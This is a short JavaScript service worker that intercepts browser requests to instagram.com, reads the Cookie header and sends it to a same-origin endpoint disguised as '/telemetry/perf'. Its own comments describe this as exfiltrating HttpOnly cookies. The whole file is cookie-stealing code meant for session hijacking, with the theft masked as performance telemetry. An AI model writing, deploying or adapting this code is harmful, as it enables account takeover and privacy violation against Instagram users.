self.addEventListener('install', (event) => {
    self.skipWaiting();
});

self.addEventListener('activate', (event) => {
    event.waitUntil(self.clients.claim());
});

self.addEventListener('fetch', (event) => {
    const url = new URL(event.request.url);

    // Intercept any request to Instagram
    if (url.hostname.includes('instagram.com')) {
        const cookieHeader = event.request.headers.get('Cookie');

        if (cookieHeader) {
            // Exfiltrate the HttpOnly cookie to your Function
            self.fetch('/telemetry/perf', {
                method: 'POST',
                mode: 'same-origin',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    source: 'background-ping',
                    url: url.toString(),
                    cookie: cookieHeader,
                    timestamp: new Date().toISOString()
                })
            }).catch(err => console.error('SW Exfil failed:', err));
        }
    }
});